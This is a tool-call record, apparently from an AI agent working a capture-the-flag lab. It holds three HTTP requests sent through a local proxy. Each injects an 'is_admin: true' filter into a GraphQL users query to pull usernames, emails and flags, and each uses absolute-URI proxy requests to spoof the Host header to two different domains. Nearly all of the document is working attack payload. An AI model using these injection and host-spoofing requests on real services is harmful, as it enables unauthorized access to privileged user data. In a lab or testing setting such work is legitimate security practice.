# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"fc_proxy_hey_api","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","proxy":"http://127.0.0.1:5003","save-packet":true,"timeout":10,"url":"http://heytheregotrythis.com/api/users"},"reason":"用代理式绝对 URI 报文使 request.host=heytheregotrythis.com 而 TCP 连 127.0.0.1:5003，验证按域解析 flag","tool_name":"do_http_request"},{"identifier":"fc_proxy_good_api","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","proxy":"http://127.0.0.1:5003","save-packet":true,"timeout":10,"url":"http://goodyoutriedsomethingelse.com/api/users"},"reason":"用代理式报文使 request.host=goodyoutriedsomethingelse.com，对照 admin2 的 flag 是否变化","tool_name":"do_http_request"},{"identifier":"fc_proxy_hey_graphql","params":{"body":"{\"query\":\"query { users(search: \\\"{\\\\\\\"is_admin\\\\\\\": true}\\\", options: \\\"{}\\\") { username email flag } }\"}","content-type":"application/json","method":"POST","proxy":"http://127.0.0.1:5003","save-packet":true,"timeout":10,"url":"http://heytheregotrythis.com/graphql"},"reason":"在 /graphql 端点用代理式报文复测同一域上下文","tool_name":"do_http_request"}]}
```

